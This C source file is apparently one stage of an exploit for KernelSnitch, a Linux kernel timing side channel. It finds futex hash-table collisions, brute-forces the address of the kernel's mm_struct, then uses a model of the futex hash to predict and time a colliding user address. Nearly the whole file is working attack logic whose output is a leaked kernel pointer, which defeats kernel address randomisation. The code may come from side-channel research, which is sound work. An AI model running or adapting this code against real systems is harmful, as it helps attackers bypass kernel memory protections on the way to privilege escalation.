/* stage2_verify.c — 验证 KernelSnitch 泄漏出的 mm_struct 与哈希模型一致（只读） */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffffc0000000ULL
#include "ks/kernelsnitch.h"

static uint32_t h(size_t addr, size_t mm) {
  futex_key_t key;
  memset(&key, 0, sizeof(key));
  key.private.mm = (void *)mm;
  key.private.address = addr & ~KS_PAGE_MASK;
  key.private.offset = addr & KS_PAGE_MASK;
  return __futex_hash(&key, 2048);
}

int main(void) {
  setvbuf(stdout, NULL, _IONBF, 0);
  int ncpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  struct kernelsnitch_shared_state *ks = kernelsnitch_setup(960, 3, ncpu, 8, 1, 0);
  kernelsnitch_find_collisions(ks);
  if (!kernelsnitch_found_collisions(ks)) { printf("[-] no collisions\n"); return 1; }
  kernelsnitch_bruteforce(ks);
  if (ks->state != KERNELSNITCH_MM_FOUND) { printf("[-] no mm\n"); return 2; }
  size_t mm = ks->mm_struct;
  printf("[+] mm=%016zx\n", mm);
  size_t T = ks->futex_addrs[0];
  uint32_t hT = h(T, mm);
  size_t off = T & 0xfff;
  size_t B = 0;
  for (size_t j = 0; j < (64ULL << 30) / 4096; j++) {
    size_t a = (size_t)ks->futexes + j * 4096 + off;
    if (h(a, mm) == hT) { B = a; break; }
  }
  if (!B) { printf("[-] no model-colliding address found\n"); return 3; }
  printf("[*] predicted colliding addr=%016zx bucket=%u\n", B, hT);
  printf("[*] measure(target)=%zu measure(predicted)=%zu\n", __measure(T), __measure(B));
  /* also measure via T's address but different bucket? compare plain empty */
  size_t E = (size_t)ks->futexes + off; /* page0 likely unrelated bucket */
  printf("[*] model bucket(E)=%u measure(E)=%zu\n", h(E, mm), __measure(E));
  return 0;
}
